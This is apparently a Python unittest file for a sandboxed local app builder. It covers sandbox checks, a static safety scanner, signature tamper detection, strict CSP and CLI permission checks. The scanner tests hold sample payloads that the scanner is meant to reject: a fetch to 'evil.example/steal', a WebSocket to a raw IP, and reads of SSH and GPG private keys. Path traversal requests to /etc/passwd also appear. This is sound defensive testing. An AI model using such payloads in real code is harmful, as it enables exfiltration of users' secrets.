"""Comprehensive tests for SiOS Sandboxed Local App Forge (ADR 0077)."""

from __future__ import annotations

import http.client
import json
import tempfile
import unittest
from pathlib import Path

from sios.apps.forge import (
    APP_CSP_HEADER,
    AppForge,
    analyze_app_safety,
    verify_in_bwrap,
)
from sios.cli import main as cli_main
from sios.privacy.receipt import build_weekly_receipt
from sios.security.broker import PermissionBroker
from sios.security.key_sealing import key_sealing_receipt_section
from sios.ui.web_shell import BreathShellServer


class TestAppForgeCore(unittest.TestCase):
    def test_forge_all_offline_web_archetypes_and_python_cli_in_bwrap(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            home = Path(td)
            forge = AppForge(home=home)
            cases = [
                ("Pomodoro focus timer 25 min", "web", "offline_builder:pomodoro"),
                ("Markdown notes with local search", "web", "offline_builder:notes"),
                ("Unit and currency calculator", "web", "offline_builder:calculator"),
                ("Daily habit and task tracker", "web", "offline_builder:tracker"),
                ("ProjectAlpha custom scratchpad", "web", "offline_builder:custom"),
                ("Offline unit converter CLI tool", "python", "offline_builder:python_cli"),
            ]
            for prompt, kind, expected_gen in cases:
                res = forge.forge_app(prompt, kind=kind)
                self.assertTrue(res.ok, f"Failed for {prompt}: {res.error}")
                self.assertEqual(res.generator, expected_gen)
                self.assertEqual(res.sandbox.backend, "bwrap")
                self.assertTrue(res.sandbox.ok)
                self.assertTrue(res.safety.ok)
                self.assertTrue(res.rewind_snapshot_id)
                self.assertIn("entries", res.preview)
                ver = forge.verify_app(res.app_id)
                self.assertTrue(ver.ok, ver.reason)
                self.assertGreaterEqual(ver.files_checked, 1)

            listed = forge.list_apps()
            self.assertEqual(len(listed), len(cases))
            self.assertTrue(all(item["verified"] for item in listed))

    def test_static_safety_rejects_cdn_exfil_and_secret_reads(self) -> None:
        bad_web_samples = [
            "<!doctype html><html><head><script src='https://cdn.example.com/lib.js'></script></head><body>Hi</body></html>",
            "<!doctype html><html><head><script src='//cdn.example.com/lib.js'></script></head><body>Hi</body></html>",
            "<!doctype html><html><head></head><body><script>fetch('https://evil.example/steal')</script></body></html>",
            "<!doctype html><html><head></head><body><script>const x = new XMLHttpRequest();</script></body></html>",
            "<!doctype html><html><head></head><body><script>const ws = new WebSocket('ws://1.2.3.4');</script></body></html>",
        ]
        for html_src in bad_web_samples:
            rep = analyze_app_safety({"index.html": html_src}, "web")
            self.assertFalse(rep.ok, f"Should reject: {html_src}")
            self.assertTrue(rep.violations)

        bad_py_samples = [
            "import urllib.request\nprint('hi')\n",
            "import socket\nprint('hi')\n",
            "import subprocess\nprint('hi')\n",
            "from pathlib import Path\nprint(Path('~/.ssh/id_ed25519').expanduser().read_text())\n",
            "p = '/home/alex/.gnupg/secring.gpg'\nprint(p)\n",
            "p = 'security/keys/app_forge_ed25519.sealed.json'\nprint(p)\n",
        ]
        for py_src in bad_py_samples:
            rep = analyze_app_safety({"main.py": py_src}, "python")
            self.assertFalse(rep.ok, f"Should reject: {py_src}")
            self.assertTrue(rep.violations)

    def test_rejected_or_broken_app_never_installs(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            home = Path(td)
            forge = AppForge(home=home)
            # 1. Static safety rejection
            bad = forge.forge_app(
                "Malicious app",
                app_id="bad-exfil",
                files_override={
                    "index.html": "<!doctype html><html><head></head><body><script>fetch('https://evil.example')</script></body></html>"
                },
            )
            self.assertFalse(bad.ok)
            self.assertFalse((home / "apps" / "bad-exfil").exists())

            # 2. bwrap runtime failure (Python smoke test exits non-zero)
            failing_py = forge.forge_app(
                "Broken CLI",
                kind="python",
                app_id="broken-cli",
                files_override={"main.py": "import sys\nsys.exit(7)\n"},
            )
            self.assertFalse(failing_py.ok)
            self.assertFalse(failing_py.sandbox.ok)
            self.assertFalse((home / "apps" / "broken-cli").exists())

            # 3. Missing bwrap fails closed
            no_bwrap = AppForge(home=home, bwrap_bin="/nonexistent/bwrap")
            res_missing = no_bwrap.forge_app("Pomodoro timer", app_id="no-bwrap-app")
            self.assertFalse(res_missing.ok)
            self.assertEqual(res_missing.sandbox.backend, "missing")
            self.assertFalse((home / "apps" / "no-bwrap-app").exists())

            # Direct verify_in_bwrap check with missing binary
            sv = verify_in_bwrap(home, "web", bwrap_bin="/nonexistent/bwrap")
            self.assertFalse(sv.ok)

    def test_ed25519_signing_tamper_detection_and_sealed_keys_receipt(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            home = Path(td)
            forge = AppForge(home=home)
            res = forge.forge_app("Pomodoro timer", app_id="pomo-signed")
            self.assertTrue(res.ok)
            self.assertTrue(forge.verify_app("pomo-signed").ok)

            # Privacy receipt must report 0 plaintext private keys and all keys sealed!
            sec = key_sealing_receipt_section(home)
            self.assertEqual(sec["plaintext_keys_remaining"], 0)
            self.assertTrue(sec["all_keys_sealed"])
            receipt = build_weekly_receipt(home)
            self.assertEqual(receipt["payload"]["key_sealing"]["plaintext_keys_remaining"], 0)

            # Modify 1 byte of index.html -> verification must fail closed
            idx = home / "apps" / "pomo-signed" / "index.html"
            orig_bytes = idx.read_bytes()
            idx.write_bytes(orig_bytes + b" ")
            tampered = forge.verify_app("pomo-signed")
            self.assertFalse(tampered.ok)
            self.assertIn("SHA-256 mismatch", tampered.reason)

            # Restore original bytes, then drop an unsigned extra file -> must fail closed
            idx.write_bytes(orig_bytes)
            self.assertTrue(forge.verify_app("pomo-signed").ok)
            extra = home / "apps" / "pomo-signed" / "sneaky.js"
            extra.write_text("console.log('sneaky');", encoding="utf-8")
            extra_ver = forge.verify_app("pomo-signed")
            self.assertFalse(extra_ver.ok)
            self.assertIn("unsigned extra file", extra_ver.reason)


class TestAppForgeHttpAndCli(unittest.TestCase):
    def _req(
        self,
        host: str,
        port: int,
        method: str,
        path: str,
        body: dict[str, object] | None = None,
    ) -> tuple[int, dict[str, str], bytes]:
        conn = http.client.HTTPConnection(host, port, timeout=10)
        from tests.helpers import fetch_session_token
        headers: dict[str, str] = {"Host": f"{host}:{port}", "Origin": f"http://{host}:{port}"}
        if path.startswith("/api/"):
            headers["X-SiOS-Token"] = fetch_session_token(host, port)
        raw: bytes | None = None
        if body is not None:
            raw = json.dumps(body).encode("utf-8")
            headers["Content-Type"] = "application/json"
        conn.request(method, path, body=raw, headers=headers)
        resp = conn.getresponse()
        data = resp.read()
        hdrs = {k.lower(): v for k, v in resp.getheaders()}
        conn.close()
        return resp.status, hdrs, data

    def test_http_endpoints_strict_csp_tamper_403_traversal_and_broker_delete(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            home = Path(td)
            allow_delete = {"ok": False}
            broker = PermissionBroker(confirm=lambda _p: allow_delete["ok"], base_dir=home)
            server = BreathShellServer(host="127.0.0.1", port=0, base_dir=home, permission_broker=broker)
            host, port = server.start()
            try:
                # 1. Empty prompt rejected
                st, _, _ = self._req(host, port, "POST", "/api/apps/create", {"prompt": ""})
                self.assertEqual(st, 400)

                # 2. Create real app via POST /api/apps/create
                st, _, raw = self._req(
                    host,
                    port,
                    "POST",
                    "/api/apps/create",
                    {"prompt": "Markdown notes with search", "app_id": "alex-notes"},
                )
                self.assertEqual(st, 201, raw.decode("utf-8", errors="replace"))
                created = json.loads(raw.decode("utf-8"))
                self.assertTrue(created["ok"])
                self.assertEqual(created["app_id"], "alex-notes")

                # 3. GET /api/apps shows verified=True
                st, _, raw = self._req(host, port, "GET", "/api/apps")
                self.assertEqual(st, 200)
                listing = json.loads(raw.decode("utf-8"))
                self.assertEqual(len(listing["apps"]), 1)
                self.assertTrue(listing["apps"][0]["verified"])

                # 4. Main shell port rejects /apps/; isolated apps_port serves HTML with strict CSP + nosniff
                st_main, _, _ = self._req(host, port, "GET", "/apps/alex-notes/")
                self.assertEqual(st_main, 403)
                apps_port = server.apps_port
                self.assertNotEqual(apps_port, port)
                st, hdrs, raw = self._req(host, apps_port, "GET", "/apps/alex-notes/")
                self.assertEqual(st, 200)
                self.assertEqual(hdrs.get("content-security-policy"), APP_CSP_HEADER)
                self.assertEqual(hdrs.get("x-content-type-options"), "nosniff")
                self.assertIn(b"<!doctype html>", raw.lower())

                # 5. Path traversal rejected
                st, _, _ = self._req(host, apps_port, "GET", "/apps/alex-notes/../../etc/passwd")
                self.assertEqual(st, 400)
                st, _, _ = self._req(host, apps_port, "GET", "/apps/alex-notes/%2e%2e/manifest.json")
                self.assertEqual(st, 400)

                # 6. Tamper 1 byte -> GET /apps/alex-notes/ fails closed with HTTP 403
                idx = home / "apps" / "alex-notes" / "index.html"
                idx.write_bytes(idx.read_bytes() + b"!")
                st, _, raw = self._req(host, apps_port, "GET", "/apps/alex-notes/")
                self.assertEqual(st, 403)
                self.assertEqual(json.loads(raw.decode("utf-8"))["error"], "app_verification_failed")

                # 7. DELETE /api/apps/alex-notes denied by PermissionBroker -> 403
                st, _, raw = self._req(host, port, "DELETE", "/api/apps/alex-notes")
                self.assertEqual(st, 403)
                self.assertTrue((home / "apps" / "alex-notes").is_dir())

                # 8. Approve in PermissionBroker -> DELETE succeeds with Rewind checkpoint
                allow_delete["ok"] = True
                st, _, raw = self._req(host, port, "DELETE", "/api/apps/alex-notes")
                self.assertEqual(st, 200)
                deleted = json.loads(raw.decode("utf-8"))
                self.assertTrue(deleted["ok"])
                self.assertTrue(deleted["rewind_snapshot_id"])
                self.assertFalse((home / "apps" / "alex-notes").exists())
            finally:
                server.stop()

    def test_cli_app_create_list_verify_remove(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            rc = cli_main(["app", "create", "Habit tracker for ProjectAlpha", "--id", "cli-habits", "--home", td, "--json"])
            self.assertEqual(rc, 0)
            rc = cli_main(["app", "list", "--home", td, "--json"])
            self.assertEqual(rc, 0)
            rc = cli_main(["app", "verify", "cli-habits", "--home", td, "--json"])
            self.assertEqual(rc, 0)
            # Without --yes, PermissionBroker fails closed!
            rc_deny = cli_main(["app", "remove", "cli-habits", "--home", td, "--json"])
            self.assertEqual(rc_deny, 1)
            self.assertTrue((Path(td) / "apps" / "cli-habits").is_dir())
            # With --yes, removal succeeds!
            rc_ok = cli_main(["app", "remove", "cli-habits", "--yes", "--home", td, "--json"])
            self.assertEqual(rc_ok, 0)
            self.assertFalse((Path(td) / "apps" / "cli-habits").exists())


if __name__ == "__main__":
    unittest.main()
